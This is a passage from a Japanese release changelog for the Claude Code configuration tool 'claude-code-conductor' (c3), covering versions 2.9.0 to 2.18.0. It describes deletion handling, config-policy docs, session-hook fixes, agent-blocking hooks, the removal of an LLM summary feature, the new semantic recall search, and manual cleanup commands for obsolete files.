    `Path.resolve()` で `.claude/` 配下確認 / `Path.is_dir()` でディレクトリ拒否 /
    `deletions.txt` 自身の自己削除拒否（Windows NTFS case-insensitive 対応）
- **新規テスト 35 件**: `tests/test_cli_update_deletions.py` に A: ユニット 14 件 /
  B: 結合 8 件 / C: 攻撃 10 件 / D: CLI 4 件 = 計 36 件（既存 DEPRECATED_PATHS
  テスト 3 件削除 → 純増 32 件）

### 撤去

- **`cli_update.py` の `DEPRECATED_PATHS` 定数 + `_warn_deprecated_paths()`
  関数**: v2.15.1 で導入した「stderr 警告のみ・削除しない」方式を完全撤去し、
  `deletions.txt` 方式に一元化。

### ドキュメント

- **`.claude/docs/config-policy.md`**:
  - §3 配布判断マトリクス 12 → 13 カテゴリ（`deletions.txt` 追加）
  - §7「既知の落とし穴」5 項目目「`deletions.txt` 自身は削除されない・
    絶対パスは無視される」追加
  - §8 残課題から「v2.18.0 予定」を完了化

### セキュリティ

- パストラバーサル / 絶対パス / Home (`~`) / Windows ドライブレター /
  バックスラッシュ / `.claude/` プレフィックス / 親遡り / シンボリックリンク経由 /
  ディレクトリ削除 / Windows case-insensitive バイパス / ANSI CSI シーケンス /
  null byte / `deletions.txt` 自身 — 計 12 種の攻撃面を構造的に防御
- Round 1 + Round 2 + Round 3 で計 17 件のレビュー指摘（CR 10 + SR 7）全件対応

### 次リリース予告

- **v2.19.0**（予定）: Breaking changes 警告 + バージョン checkpoint。
  `c3 update` 実行時に前回バージョンとの diff から breaking changes 一覧を表示する。

### 影響

- **既存利用先**: `c3 update` 実行時に過去廃止 16 ファイルの削除候補が表示される。
  デフォルトは確認プロンプト（`N`）のため、誤削除事故は発生しない。
- **CI / 自動化環境**: `--yes` フラグを明示しない限り従来通り（プロンプトで止まる）。
- **既存テスト**: 944 → 979 PASS（純増 35 件）、API 互換性完全維持。

---

## v2.17.0 (2026-05-24)

**基盤整備リリース第 1 弾**: 設定階層と配布判断ルールを canonical 化する。
コード変更は最小（docstring 追記のみ）、API 互換性完全維持、利用先への影響なし。

### 追加

- **`.claude/docs/config-policy.md` を新規作成（308 行）**: 設定階層と配布判断ルールを
  canonical 化する。主要構成は以下:
  - §1 設定ファイル所在マップ（配布元と利用先での所在を一覧化）
  - §2 設定優先順位（3 レイヤー: ツール権限 / 自動承認パターン / LLM 指示）と書き込み権限マトリクス
  - §3 配布判断マトリクス（12 カテゴリ、`_excludes.py` の `EXCLUDE_PATTERNS` / `KEEP_PATTERNS`
    と完全照合済み）
  - §4 `settings.local.json` 運用の原則（`git add -f` リスク警告 / `c3 init` は `.gitignore`
    を自動編集しないため手動追記が必要な点を明記）
  - §5 プラットフォーム別 config 整合（canonical は `.claude/`、`.codex/` / `.cursor/` /
    `.agents/` は adapter 生成物）
  - §6 3 ファイル同期ルール（`.gitignore` / `_excludes.py` / `hatch_build.py`）
  - §7 既知の落とし穴（`hooks` セクションの完全上書き / `taxonomy.md` の特殊扱い /
    `rules/promoted/` を `c3 update` が触らない / `permission_rules.json` の `auto_allow`
    過度設定リスク）
  - §8 参照先
- **`src/c3/_excludes.py` / `hatch_build.py` の docstring**:
  両ファイル冒頭の docstring 末尾に「See `.claude/docs/config-policy.md`」参照を
  完全一致 1 文で追記（3 ファイル同期の精神に則る）。定数 `EXCLUDE_PATTERNS` /
  `KEEP_PATTERNS` は変更なし。
- **`.claude/CLAUDE.md`**: Directory Structure セクション末尾に config-policy.md
  への参照を 1 行追加。

### 背景・経緯

`.claude/docs/C3のconfig_policyとversion_upgradeの考慮点と超えるべき壁.md`（2026-05-22
作成、配布元専用）で整理された「基盤整備 3 連発」のうち、規模「小 × 2」の高優先項目
を 1 リリースで完結させた。アーキテクト段階の実装照合で以下 3 点を初期素案から
訂正:
- 配布判断マトリクス 10 → 12 カテゴリ（`permission_rules.json` 独立追加、例外 3 件明示）
- 章数 7 → 8（§7「既知の落とし穴」追加）
- 「5 段優先順位」→「3 レイヤー」（実装と乖離していたため修正）

### 次リリース予告

- **v2.18.0** (予定): `c3 update` が削除を検出しない問題（`c3_update_no_delete_detection`
  パターン）の解消。`deletions.txt` 方式で配布物に削除すべきパス一覧を含める。
- **v2.19.0** (予定): Breaking changes 警告 + バージョン checkpoint。`c3 update`
  実行時に前回バージョンとの diff から breaking changes 一覧を表示する。

### 影響

- 既存利用先: なし。doc 追加 + docstring 追記のみで、コード挙動・CLI 挙動・wheel
  配布物の構造（`_template/.claude/docs/` 配下に `config-policy.md` 追加のみ）に
  破壊的変更はない。
- 既存テスト: 944 PASS / 4 skip 維持。
- レビュー対応: Round 1 code-review 4 件（M-01 / M-02 / L-01 / L-02）+ Round 2
  security-review 3 件（SR-M-01 / SR-L-01 / SR-L-02）を計 3 ラウンドで全件解消。

---

## v2.16.0 (2026-05-24)

### 修正

- **stop.py: 最終応答が古いまま残るバグを修正**:
  `_apply_session_updates` の `if message and '- 最終応答:' not in updated:`
  ガードにより、1 日に複数 Claude セッションがあると最初のセッションの最終
  応答が一日中残り続けていた。`re.sub` で最新メッセージに上書きする方式に
  変更。同一 stop hook 呼び出し内の冪等性は `session_stop.py` の単一プロセス +
  `stop_hook_active` 早期 return で従来通り担保されている。

### 追加

- **stop.py: 残タスクの前日自動引き継ぎ機能**:
  新規ヘルパー `_inherit_backlog_from_latest_session` を追加し、
  `ensure_session_file` の新規作成パスで `SESSIONS_DIR` 内の直近過去 `.tmp`
  から `## 残タスク` セクションの `- [ ]` 行のみを抽出して当日ファイルに
  引き継ぐ。既存当日ファイルがある場合 (`FileExistsError` ブランチ) は
  発動せずユーザー編集を尊重する。`init-session` Step 1.5（git log 照合）が
  これまで空ファイルでは何も検出できなかった問題を構造的に解消。
- **過去ファイル由来の制御文字サニタイズ** [SR-V-001]:
  `_INHERIT_SANITIZE_RE` を導入し、過去ファイルから引き継ぐ `- [ ]` 行に
  含まれる C0/C1 制御文字 (`\x00-\x08` / `\x0b-\x1f` / `\x7f-\x9f`) と
  U+2028 / U+2029 を除去。タブ (`\x09`) と通常スペース (`\x20`) は保持。
  universal newlines による `\r` の `\n` 変換と二層で防御することで、
  過去ファイル改ざんによる端末インジェクションを構造的に防ぐ。
- **新規ヘルパー `_inherit_backlog_from_latest_session` の `sessions_dir`
  引数**: テスト時にモジュールグローバル `SESSIONS_DIR` を差し替えずに
  動作確認できるよう、`sessions_dir: str | None = None` 引数を追加。
  `ensure_session_file` からは `sessions_dir=SESSIONS_DIR` を明示渡し。

### 改善

- **`_apply_session_updates` の `re.sub` 置換文字列を lambda 形式に統一**:
  上書き分岐 / 追記分岐の両方で `lambda _: replacement` または
  `lambda m: ...` 形式に統一し、LLM 出力由来の `\1` 等が後方参照として
  解釈されるリスクを構造的に防御。
- **アトミック書き込みの tempfile suffix を `.writing` に変更**:
  `_inherit_backlog_from_latest_session` 内の一時ファイルが `.tmp`
  フィルタと誤検出される可能性を排除（書き込み途中の一時ファイルを
  `YYYYMMDD.tmp` として誤認することを構造的に防ぐ）。

### 回帰防御

- `tests/test_stop_additional.py` に新規 10 件のテスト追加:
  - `TestAppendLastMessageOverwrite` (3 件): 最終応答上書き / 他セクション
    保全 / 冪等性
  - `TestInheritBacklogFromLatestSession` (4 件): 引き継ぎ動作 / 過去
    ファイル無し / 既存当日ファイル保護 / 完了済みのみケース
  - `TestInheritBacklogControlCharSanitize` (1 件): 制御文字・ANSI・
    U+2028/U+2029 の除去とタブ・スペース保持
  - `TestInheritBacklogSessionsDirArg` (1 件): `sessions_dir` 引数経路
  - `TestInheritBacklogNewPathOSErrorGuard` (1 件): `new_path` 読み込み
    OSError の伝播防止
- pytest フル実行: **944 passed** / 4 skipped / 0 regression

### 内部

- `_inherit_backlog_from_latest_session` の `new_path` 読み込みに
  `try/except OSError: return` を追加。Stop hook プロセスの異常終了を防ぐ。
- `_INHERIT_SANITIZE_RE` の U+2028 / U+2029 は `chr(0x2028)` + `chr(0x2029)`
  の連結で構築（raw string が `\uXXXX` を解釈しないため、表記揺れを排除）。
- `tests/test_stop_additional.py`: `from session_utils import extract_section`
  をファイル先頭に集約 / `_setup` 戻り値型ヒントを精緻化。

---

## v2.15.2 (2026-05-24)

### 改善

- **parallel-agents skill Step 2-F-3 を縮小**: Claude Code 2.1.150 で
  `isolation:"worktree"` 付き Agent 完了時の worktree auto-cleanup 動作を
  4 シナリオ (foreground / background / 並列 / 失敗 exit 1) で確定検証。
  従来の「親 Claude が `git worktree remove -f -f` を毎回実行」を
  「残留チェック + `git worktree prune` のみ」に縮小。
  古い Claude Code バージョン (< 2.1.150) や稀な外部要因による cleanup
  失敗時のフォールバック手順は残置。
- Step 2-E (リトライ) と 知識蓄積セクションも同方針に整合化。

### 追加

- **`.claude/docs/parallel-agents-setup.md` 新規**: parallel-agents
  利用者向けの推奨個人設定リファレンス。`worktree.baseRef: "head"` /
  Claude Code バージョン要件 / トラブルシュート手順を集約。
- **README.md に「推奨個人設定」セクション**: 最小設定例と詳細 docs への
  リンクを `parallel-agents` 紹介の直後に追加。

### 回帰防御

- `tests/test_db.py` 新規 (4 + 1 件): `locate_c3_db` の env 優先 /
  C3_PO_DB_PATH legacy fallback / 親遡り / 無効 env fallback /
  ディレクトリ指定 fallback の各経路を契約として固定。
- `tests/test_worktree_guard.py` に env gate 未設定時の no-op テスト
  追加 (PO_WORKTREE_GUARD env 廃止移行を機械検出する番犬テスト)。
- 合計 5 件追加で 928 → 934 PASS (回帰なし)。

### 配布

- `.claude/docs/C3_tier_routing_cost_integration_設計.md` (個人作業ノート)
  を 3 ファイル同期 (.gitignore / `_excludes.py` / `hatch_build.py`) で
  配布除外。

### 内部整理

- SKILL.md (LLM 向け) と人間向け推奨ドキュメントの責務を文書ヒエラルキー
  思想 (SKILL.md = LLM 行動指針 / docs = 人間リファレンス) に従って分離。

---

## v2.15.1 (2026-05-22)

### 変更
- C3 `/code-review` skill を `/review-phase` にリネーム。
  Claude Code v2.1.147 で Built-in `/code-review` が新規追加され、
  コマンド名が完全衝突したため。

### 配布先での手動クリーンアップ手順（必須）

`c3 update` は配布物の削除を検出しないため、配布先プロジェクトで以下を手動実行:

**bash / macOS / Linux:**
```bash
rm -rf .claude/skills/code-review/
```

**PowerShell (Windows):**
```powershell
Remove-Item -Recurse -Force .claude\skills\code-review\
```

---

## v2.15.0 (2026-05-22)

### 変更
- planner / code-reviewer / security-reviewer 用の長文ガイドライン 3 ファイルを
  `.claude/rules/` から `.claude/skills/dev-workflow/references/` に移動。
  Claude Code 公式仕様で `.claude/rules/*.md` が全文自動ロードされコンテキストを
  常時 ~10.8k tokens 圧迫していた問題を解消。
  - `plan-design-guidelines.md`
  - `code-review-checklist.md`
  - `security-review-checklist.md`

### 配布先での手動クリーンアップ手順（必須）

`c3 update` は配布物の削除を検出しないため、配布先プロジェクトで以下を手動実行:

```bash
rm .claude/rules/plan-design-guidelines.md
rm .claude/rules/code-review-checklist.md
rm .claude/rules/security-review-checklist.md
```

**PowerShell (Windows):**
```powershell
Remove-Item .claude\rules\plan-design-guidelines.md
Remove-Item .claude\rules\code-review-checklist.md
Remove-Item .claude\rules\security-review-checklist.md
```

### ドキュメント
- taxonomy.md に「長文ガイドラインは skills/<name>/references/ に置く」設計指針を明記
- decisions.md に新 ADR を追加

---

## [2.14.2] - 2026-05-22

### 個人ドキュメントの wheel 配布除外

配布元 `.claude/docs/` 配下に置く開発検討メモ（個人ノート）を、wheel 配布物および `c3 init` / `c3 update` の対象から除外するための除外パターンを追加した。

- `src/c3/_excludes.py` の `EXCLUDE_PATTERNS` を更新
- `hatch_build.py` の `EXCLUDE_PATTERNS` を更新（3 ファイル同期グループ）
- `.gitignore` を更新
- wheel ビルド検証で `c3/_template/.claude/docs/` への混入なしを確認

#### 利用先への影響

なし。本リリースは配布元の build 時除外パターンのみの修正で、利用先の `.claude/docs/` 配下に影響しない。

---

## [2.14.1] - 2026-05-21

### Hotfix: worktrees ファイルの wheel 混入を防止

v2.14.0 wheel に `.claude/worktrees/agent-*/` 配下の一時ファイル（旧 parallel-agents 実行残骸の code-review-report 等）が混入していた問題を修正。

- `_excludes.py` および `hatch_build.py` の `EXCLUDE_PATTERNS` に `"worktrees/*"` を追加
- 利用先環境への `c3 update` 時に不要な worktree レポートが配布されないことを確認
- `.gitignore` には v2.13.0 時点で既に追加済みだったが、3 ファイル同期グループの `_excludes.py` / `hatch_build.py` 側が更新漏れだった

#### Migration

`pip install -U claude-code-conductor==2.14.1` で適用されます。
v2.14.0 を既に `c3 update` で適用済みの場合、`.claude/worktrees/` 配下に不要ファイルが残っているため手動で `rm -rf .claude/worktrees/` で削除してください（次回 parallel-agents 実行時に必要な worktree は自動再作成されます）。

---

## [2.14.0] - 2026-05-21

### ルール違反防止策の機械的強制（R5/R6 hook）

2026-05-21 のフルワークフロー動作確認で露呈した 2 件のルール違反に対する構造的対策。
LLM の暴走に対する防御層を強化した（D-012 実装履歴に追記）。

#### 新規 hook（配布対象）

- **`.claude/hooks/check_agent_invocation.py`** 新規（**R5**: PreToolUse Agent）
  - `subagent_type=code-reviewer/security-reviewer` AND `isolation="worktree"` の組み合わせを **exit 2 でブロック**
  - worktree 自動クリーンアップによる `.claude/reports/*.md`（gitignored）消失を防ぐ
  - `tool_input` キー欠落時は exit 0 にフォールバック（fail-safe）。`C3_HOOK_DEBUG=1` で payload をログ出力可能
- **`.claude/hooks/planner_check.py`** 新規（**R2/R4/R6**: PostToolUse Write/Edit）
  - `.dev/_planner_check.py` から汎用ルール R2（reviewer タイムスタンプ禁止）/ R4（writes 衝突）を移植して配布対象化
  - **R6 新規**: plan-report のタスク総数 >= 3 かつ reviewer 系タスク 0 件で **WARN**（レビュー全削除検出。閾値で小規模単発タスクは除外）

#### 既存 hook の整理

- **`.dev/hooks/_planner_check.py`**: C3 固有の R3（`src/c3/_template/` 書き込み禁止）のみに減量。R2/R4 は配布 hook へ移動

#### 教育層の更新

- **`rules/plan-design-guidelines.md`**: R5/R6 を明文化し、検査リストに追加
- **`agents/planner.md`**: Workflow / Tools & Constraints で R5/R6 の hook 経由検出を明記
- **`skills/parallel-agents/SKILL.md`**: 既存の R5 教育文に「hook で機械強制される」注記追加
- **`docs/decisions.md`**: D-012 実装履歴に v2.14.0 hook 追加を追記

#### テスト

- **`tests/hooks/test_check_agent_invocation.py`** 新規（R5 BLOCK/PASS/fail-safe 15 件）
- **`tests/hooks/test_planner_check.py`**: 配布 hook 対象に切り替え + R6 テスト 4 件追加
- **`tests/hooks/test_planner_check_dev.py`** 新規（dev-only R3 テスト 6 件、既存テスト分離）

#### Migration（既存利用先環境向け）

`c3 update` で `.claude/settings.json` の hook 登録が追加されない場合、手動で以下を追加してください:

**PreToolUse の Agent matcher（R5）:**
```json
{
  "matcher": "Agent",
  "hooks": [
    {
      "type": "command",
      "command": "python",
      "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/check_agent_invocation.py"]
    }
  ]
}
```

**PostToolUse の Write/Edit に planner_check 追加（R2/R4/R6）:**
既存の post_tool.py に並べる形で planner_check.py を追加してください。

詳細は `.claude/settings.json` の更新後の構造を参照。

---

## [2.13.0] - 2026-05-21

### Agent 軽量化: 「ペルソナ」と「手順・テンプレート」の分離（D-012）

v2.12.0 の「ファイル配置境界」整理に続き、**ファイル内容構造**を整理した。
肥大化していた 2 つの agent 定義から「処理手順」「マークダウンテンプレート」を外出ししてペルソナ定義のみを残した。

> **検証結果による方針修正**: 当初は `dev-workflow/SKILL.md` (642 行) を `phase-a〜phase-e/phase-debug` の 6 skill に分割する案も実装したが、フルワークフロー実走でレビューサイクル中の各 phase skill 重複読み込みによりモノリシック版よりコンテキストコストが高くなることを確認したため revert した。**単一 SKILL.md 維持の方がコンテキスト効率が良い**ことを D-012 に実測根拠として追記。

#### Agent 軽量化

- **`agents/planner.md`** (172 行 → 66 行): 並列実行設計指針・自動検査ルール R2-R4 を `.claude/rules/plan-design-guidelines.md` に外出し。Workflow Before で明示 Read することで二重防御
- **`agents/project-setup.md`** (126 行 → 77 行): Markdown テンプレートと言語→拡張子マッピングを `skills/setup/templates/` と `skills/setup/reference.md` に外出し

phase-a / phase-b / phase-c / phase-d / phase-e / phase-debug の 6 skill 分割を試行し、フルワークフロー実走で検証した結果、レビューループ中の重複読み込みでコンテキスト消費がモノリシック版より悪化することを確認したため revert した。`dev-workflow/SKILL.md` は v2.12.0 同様 642 行の単一ファイルに戻している。

#### 新規ファイル

- **`rules/plan-design-guidelines.md`** 新規（depends_on 設計指針・TDD 3-wave 分解・writes 衝突回避・自動検査 R2/R3/R4・出力直前の自己チェックリスト）
- **`skills/setup/templates/coding-standards-template.md`** 新規（`{LANG_PATHS}` 等のプレースホルダを持つ雛形）
- **`skills/setup/templates/project-conventions-template.md`** 新規
- **`skills/setup/reference.md`** 新規（言語→拡張子 glob マッピング・公式スタイルガイド参照先）

#### Skill 更新

- **`skills/setup/SKILL.md`**: Step 3 のプロンプトを `templates/` と `reference.md` への参照を含む形に書き換え

#### ドキュメント

- **`docs/decisions.md`**: **D-012 追加**（Agent 本体の「ペルソナ」と「手順」分離ルール。フェーズ分割は revert した実測根拠も併記）
- **`docs/taxonomy.md`**: 「Agent 定義の書き方」セクション追加、skill サブディレクトリ規約（`templates/` / `reference.md` / `scripts/` / `examples/`）の用途分担を明文化

#### テスト

- **`tests/skills/test_planner_lightweight.py`** 新規（planner.md 80 行制限 + 外出し済みセクション不在確認 + plan-design-guidelines.md 参照確認）
- **`tests/skills/test_setup_templates.py`** 新規（templates/ と reference.md の存在・プレースホルダ検証）

#### Migration（既存利用先環境向け）

`c3 update` は配布物の **追加** には対応するが、ローカル改変済みファイルは手動マージが必要。
カスタムで `.claude/agents/planner.md` / `.claude/agents/project-setup.md` を改変している場合は事前にバックアップしてください。

1. `pip install -U claude-code-conductor`
2. `c3 update --dry-run` で diff を確認
3. ローカル改変がなければ `c3 update`
4. ローカル改変があれば手動マージ

ローカル改変が無い場合、既存ファイル（`agents/planner.md` / `agents/project-setup.md` / `skills/setup/SKILL.md`）が自動更新され、`rules/plan-design-guidelines.md` / `skills/setup/templates/` / `skills/setup/reference.md` が新規追加されます。

---

## [2.12.0] - 2026-05-21

### タクソノミー棚卸（hooks/ 整理）

- **skill-callable CLI ヘルパーの再配置**: `review_hint_inject.py` / `record_review_decision.py` / `record_tier_outcome.py` を `.claude/hooks/` から `.claude/skills/dev-workflow/scripts/` に移動。`hooks/` は Claude Code のイベントフックとそのヘルパーモジュール専用とする
- **`subagent_log.py` を削除**: PO（Parallel Orchestra、v2.0.0 廃止）時代の残骸。SubagentStart/Stop イベントの開発用ロギングフック
- **`taxonomy.md` / `decisions.md` 更新**: skills の「オーケストレーション skill」「ユーティリティ skill」2 種類分類を追記、D-010 / D-011 を追加（フック拡張・promoted スキルパス変更）
- **`record_review_decision.py` に文字数 / バイト数上限を導入**: `MAX_FINDING_LEN=2000` / `MAX_REASON_LEN=2000` / `MAX_FIELD_BYTES=8192` で DB 肥大化を防止
- **`review_hint_inject.py` に `ALLOWED_REPORT_DIR` パスガード**: `.claude/reports/` 配下のみ許可（パストラバーサル防御）

#### Migration（既存利用先環境向け cleanup 手順）

`c3 update` は配布物の削除を検出しないため、`pip install -U claude-code-conductor` 後に以下を手動実行してください。

**1. 旧 hooks/ 配下の skill-callable スクリプトを削除**

POSIX（Linux/macOS）:
```bash
rm -f .claude/hooks/review_hint_inject.py
rm -f .claude/hooks/record_review_decision.py
rm -f .claude/hooks/record_tier_outcome.py
rm -f .claude/hooks/subagent_log.py
```

PowerShell（Windows）:
```powershell
Remove-Item -Force .claude\hooks\review_hint_inject.py
Remove-Item -Force .claude\hooks\record_review_decision.py
Remove-Item -Force .claude\hooks\record_tier_outcome.py
Remove-Item -Force .claude\hooks\subagent_log.py
```

**2. `.claude/settings.local.json` から `subagent_log.py` 関連を削除**（個人ファイル）

- `permissions.allow` の `"Bash(python .claude/hooks/subagent_log.py*)"` エントリ
- `hooks.SubagentStart` ブロック全体（subagent_log.py を呼ぶもの）
- `hooks.SubagentStop` ブロック全体（同上）

**3. `.claude/settings.json` の `permissions.allow` を新パスに置換**

```diff
- "Bash(python .claude/hooks/review_hint_inject.py*)",
- "Bash(python .claude/hooks/record_review_decision.py*)",
- "Bash(python .claude/hooks/record_tier_outcome.py*)",
+ "Bash(python .claude/skills/dev-workflow/scripts/review_hint_inject.py*)",
+ "Bash(python .claude/skills/dev-workflow/scripts/record_review_decision.py*)",
+ "Bash(python .claude/skills/dev-workflow/scripts/record_tier_outcome.py*)",
```

**4. 確認**

```bash
# 旧パス参照が残っていないか確認
grep -r "\.claude/hooks/review_hint_inject\|\.claude/hooks/record_review_decision\|\.claude/hooks/record_tier_outcome\|\.claude/hooks/subagent_log" .claude/ || echo "OK: 旧パス参照なし"
```

---

## [2.11.0] - 2026-05-21

### 破壊的変更: summarize-memory 機能の廃止

`.claude/memory/llm_summary.md` を生成・自動注入していた `summarize-memory` エージェント機能を完全に廃止した。LLM 出力に narration テキストや tool-call XML マークアップが混入する汚染が数日おきに再発しており（Issue #2 として追跡）、SKILL.md のプロンプト制約・サニタイザでは構造的に修復困難と判断した。`patterns.json` ベースの promotion 候補と MVP セッション集約（`consolidated_summary.md`）は維持。長期記憶の代替として `c3 recall`（v2.10.0 で追加）の意味検索を利用すること。

### 削除

- **`summarize-memory` エージェント / スキル**
  - `.claude/agents/summarize-memory.md`
  - `.claude/skills/summarize-memory/SKILL.md`
- **Stop hook Phase 3**（LLM 要約エージェント起動フラグ制御）
  - `.claude/hooks/session_stop.py` の `_FLAG_PATH` / `_FLAG_DONE_CONTENT` / `_AGENT_INSTRUCTION` 定数
  - `_needs_summary()` / `_create_flag()` / `_handle_flag_phase()` / `_sanitize_llm_summary()` 関数
- **`consolidate_memory.py` の LLM 関連 API**
  - 関数: `build_llm_summary_section()` / `_spawn_detached_llm()` / `_llm_only_main()` / `_ensure_llm_summary_placeholder()` / `_write_llm_summary_extract()` / `_acquire_llm_lock()` / `_release_llm_lock()` / `_escape_for_xml()` / `_build_llm_prompt()` / `_parse_today_arg()`
  - 定数: `_LLM_INPUT_MAX_CHARS` / `_LLM_OUTPUT_MAX_CHARS` / `_LLM_TIMEOUT_SEC` / `_LLM_DEPTH_ENV` / `LLM_SUMMARY_FILE_NAME` / `LLM_SUMMARY_PATH` / `LLM_SUMMARY_PLACEHOLDER` / `LOCK_PATH` / `LOCK_STALE_SEC` / `LLM_ONLY_FLAG`
  - `write_summary()` の `enable_llm` パラメータ（破壊的シグネチャ変更）
  - `consolidate_memory.py --llm-only <iso>` モード
- **配布除外パターン**: `memory/llm_summary.md` を `.gitignore` / `src/c3/_excludes.py` / `hatch_build.py` から削除（生成自体しなくなったため）

### 変更

- **`.claude/CLAUDE.md`**: `@memory/llm_summary.md` の自動注入参照を削除
- **テストの整理**: `tests/hooks/test_consolidate_memory.py` から LLM 関連 13 クラス約 43 件、`tests/hooks/test_session_stop.py` から Phase 3 関連 3 クラス計 14 件を削除（871 件 → 814 件）

### Migration（既存利用先環境向け cleanup 手順）

`c3 update` は配布物の削除を検出しないため、`pip install -U claude-code-conductor` 後に以下を手動実行してください。

```bash
# 1. CLAUDE.md の自動注入参照を削除
#    .claude/CLAUDE.md の `@memory/llm_summary.md` 行を手動編集で削除

# 2. ランタイム生成物を削除（gitignored）
rm -f .claude/memory/llm_summary.md
rm -f .claude/state/llm_summary_agent_requested.flag
rm -f .claude/state/consolidate_llm.lock

# 3. 不要になったエージェント / スキルを削除
rm -f .claude/agents/summarize-memory.md
rm -rf .claude/skills/summarize-memory/
```

### 根拠

- 数日おきに発生する LLM 出力の汚染（narration テキストや内部 tool-call XML マークアップが Write content に混入）が SKILL.md のプロンプト制約 / サニタイザでは構造的に修復困難
- `@memory/llm_summary.md` 経由で汚染が次セッションへ自己増殖する設計上の脆さ
- 効果が限定的：要約に「再発パターン」と記録されているにも関わらず同じ問題が繰り返し再発し、LLM の行動変容に繋がっていない
- 約 1900 行のプロダクションコード + 約 2500 行のテストという過大な投資に対する費用対効果の悪化
- 代替手段：`c3 recall` の HNSW + 多言語 embedding によるオンデマンド意味検索（v2.10.0 で導入済み）でセッション履歴を必要時に取得可能

---

## [2.10.0] - 2026-05-19

### 概要

業務環境で蓄積される `.claude/memory/sessions/` / `.claude/agent-memory/` / `.claude/reports/archive/` / `.claude/memory/patterns.json` を意味検索（HNSW + 多言語 embedding）で再利用できる `c3 recall` 機能を追加。fastembed + `sentence-transformers/paraphrase-multilingual-MiniLM-L12-v2`（384 dim, ~220MB, Apache-2.0, ~50 言語対応）で日本語・英語・コードを横断検索する CLI と、LLM 自律呼び出し用の `/recall` Skill を同梱。設計書 `.claude/docs/C3_hnsw_機能追加詳細設計.md` 準拠（fastembed 公式 onnx に上がっていない `intfloat/multilingual-e5-small` ではなく MiniLM-L12-v2 を採用、E5 プレフィックス自動付与は E5 系モデル選択時のみに切替）。

### 追加

- **`c3 recall` CLI サブコマンド** (`src/c3/cli_recall.py`)
  - `c3 recall search "<query>"` — 意味検索を実行。`--top` / `--source` / `--min-score` / `--json` をサポート（既定 top=5, min-score=0.3）
  - `c3 recall "<query>"` — 省略形。`c3 recall search "<query>"` と同義（`src/c3/cli.py` の `_rewrite_recall_shortcut`）
  - `c3 recall rebuild [--force] [--source SOURCE]` — インデックスを `.claude/state/recall.hnsw` に再構築（atomic write + `.bak` 保持）
  - `c3 recall stats [--json]` — チャンク数・ソース別内訳・モデル名・最終 rebuild 日時を表示（fastembed ロード不要）
- **`src/c3/recall_chunker.py`** — Markdown `##` 見出し単位 → 1000 文字超は 100 文字重複窓で再分割（E5 の 512 token 上限と整合）
- **`src/c3/embedding.py`** — `Embedder` ABC + `FastEmbedBackend`。デフォルトは MiniLM-L12-v2（プレフィックス不要）。`intfloat/multilingual-e5-{small,base,large}` を指定した場合のみ `query: ` / `passage: ` プレフィックスを自動付与
- **`src/c3/recall_index.py`** — HNSW (`cosine` / M=16 / ef_construction=200 / ef_query=50) + `recall_meta.json` のラッパー。`.claude/memory/sessions/*.tmp` / `.claude/agent-memory/**/*.md` / `.claude/reports/archive/*.md` / `.claude/memory/patterns.json` の収集ロジックも提供
- **`/recall` Skill** (`.claude/skills/recall/SKILL.md`) — LLM 自律呼び出し用。設計書 §7 準拠の `name:` / `description:` / `allowed-tools:` フロントマター形式
- **UserPromptSubmit hook** (`.claude/hooks/recall_inject.py`) — ユーザーのプロンプトを受けて自動で `c3 recall search` を実行し、上位 3 件を `additionalContext` として親 Claude に注入する。**「現タスクと無関係なら無視してください」と前置きして AI に判断を委譲する設計（α 案）**。短い prompt / スラッシュコマンド / @mention / index 未構築時は silent no-op。`C3_RECALL_HOOK_DISABLE=1` で停止可
- **ステール検出 → AskUserQuestion 連携** (`.claude/hooks/recall_inject.py::index_is_stale`) — hook がソース mtime と index mtime を比較してインデックスが古い場合、`additionalContext` の冒頭に「AskUserQuestion で `今すぐ rebuild する / 後で / 無視` の 3 択をユーザーに提示してください」というディレクティブを追加。親 Claude が読み取って AskUserQuestion を発火し、ユーザーが「今すぐ rebuild」を選んだ場合は Bash で `c3 recall rebuild` を実行する流れ。同一セッション中に「後で」「無視」を選んだら再尋問しない方針を SKILL.md に明記
- **`LICENSES/` ディレクトリ** — Apache-2.0 / MIT の出典明示用に新設。chroma-hnswlib / fastembed / onnxruntime / sentence-transformers/paraphrase-multilingual-MiniLM-L12-v2 の 4 セット同梱

### 変更

- **必須依存追加** (`pyproject.toml`): `chroma-hnswlib>=0.7.6` / `fastembed>=0.8.0`。fastembed は torch 非依存で +220MB 程度（onnxruntime + 多言語 MiniLM モデル）
- **wheel `force-include`** (`pyproject.toml`): `LICENSES/` ディレクトリを `c3/LICENSES` として同梱
- **`.gitignore` / `_excludes.py` / `hatch_build.py`** — `.claude/state/*` 既存除外で `recall.hnsw` / `recall_meta.json` は自動的に Git 管理外。`fastembed_cache/` / `.fastembed_cache/` の fail-safe 除外を `.gitignore` に追加

### 配布の取り扱い

- HNSW インデックス本体 (`recall.hnsw`) / メタデータ (`recall_meta.json`) は `.claude/state/*` で除外、各環境で `c3 recall rebuild` により再生成
- fastembed のモデルファイル (~150MB) は `~/.cache/fastembed/` にキャッシュ（環境変数 `FASTEMBED_CACHE_PATH` で変更可）。Git 管理対象外
- 業務利用先で `c3 update` 経由で受け取れる（破壊的変更なし）

### 既知事項

- 初回 `c3 recall rebuild` 時に fastembed がモデルをダウンロードする（~220MB、オフライン環境では `FASTEMBED_CACHE_PATH` を社内 NAS 等に向ける運用が必要）
- インデックスのステール検出は mtime ベース。`c3 recall search` 時に古い場合は stderr で警告するが、検索自体は続行する
- 検索しきい値: `--min-score` の既定は `0.3`（E2E 検証で実用的と判断）。0.5+ にすると強い類似のみ、0.0 で無効化
- fastembed の mean pooling 警告（情報メッセージ）は `embedding.py` 側で抑制済み。挙動は sentence-transformers 公式と整合しており、結果に問題なし

### セキュリティ告知（SR-H-1: 推移的依存 urllib3）

`urllib3 <= 2.6.3` に既知脆弱性が報告されています。C3 の直接依存ではありませんが、`fastembed → huggingface-hub → urllib3` 経由で間接的に利用されます。利用環境で `pip install -U urllib3` を実行し、2.7.0 以上にアップデートすることを推奨します。

---

## [2.9.0] - 2026-05-19

### 概要

リポジトリ全体（src/c3 + .claude/hooks + .claude/skills + .claude/agents + tests）に対して code-reviewer と security-reviewer を並列実行し、全重大度（Critical / High / Medium / Low）の指摘ゼロまで修正サイクルを回す全体監査リリース。バッチ A（コア実装 25 ファイル）/ バッチ B（Hooks + Skills + Agents 47 ファイル）/ バッチ C（テストコード 約50 ファイル）の三段構成で実施し、合計 30 件超のレビュー指摘を解消。同時に過去から放置されていたテスト 22 件失敗を全件解消し、全 746 テスト + 3 skipped で PASS 確定。

### 追加

